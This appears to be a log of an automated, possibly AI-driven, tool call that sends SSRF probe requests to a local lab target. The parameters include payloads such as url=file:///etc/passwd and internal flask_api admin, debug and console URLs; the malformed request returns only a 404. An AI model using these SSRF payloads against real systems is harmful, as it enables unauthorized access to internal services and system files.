# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2
- **Identifier**: ssrf_protocol_and_route_enum
- **Call ID**: 3EcDDCyxRUQZzeCBRjeHseuLNQT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32862
concurrent: 7
delay-seconds: 0
https: auto
max-body-size: 8192
method: GET
paths: \n/api/set?url=http://127.0.0.1:8081/\n/api/set?url=file:///etc/passwd\n/api/set?url=http://flask_api:8081/\n/api/set?url=http://flask_api:8081/script\n/api/set?url=http://flask_api:8081/admin\n/api/set?url=http://flask_api:8081/debug\n/api/set?url=http://flask_api:8081/console\n
redirect-times: 3
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 7, Delay: 0.00s, Timeout: 15s
[info] Starting concurrent batch requests...
[info] [1/1] \n/api/set?url=http://127.0.0.1:8081/\n/api/set?url=file:///etc/passwd\n/api/set?url=http://flask_api:8081/\n/api/set?url=http://flask_api:8081/script\n/api/set?url=http://flask_api:8081/admin\n/api/set?url=http://flask_api:8081/debug\n/api/set?url=http://flask_api:8081/console\n -> Status: 404, Size: 555 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-461308829.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: \n/api/set?url=http://127.0.0.1:8081/\n/api/set?url=file:///etc/passwd\n/api/set?url=http://flask_api:8081/\n/api/set?url=http://flask_api:8081/script\n/api/set?url=http://flask_api:8081/admin\n/api/set?url=http://flask_api:8081/debug\n/api/set?url=http://flask_api:8081/console\n
Status: 404
Size: 555 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Server: nginx/1.31.1
Date: Wed, 03 Jun 2026 06:40:42 GMT
Content-Type: text/html
Connection: keep-alive
Content-Length: 555

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.31.1</center>
</body>
</html>
<!-- a padding to disable MSIE and Chrome friendly error page -->
<!-- a padding to disable MSIE and Chrome friendly error page -->
<!-- a padding to disable MSIE and Chrome friendly error page -->
<!-- a padding to disable MSIE and Chrome friendly error page -->
<!-- a padding to disable MSIE and Chrome friendly error page -->
<!-- a padding to disable MSIE and Chrome friendly error page -->



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \n/api/set?url=http://127.0.0.1:8081/\n/api/s...   404      555       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
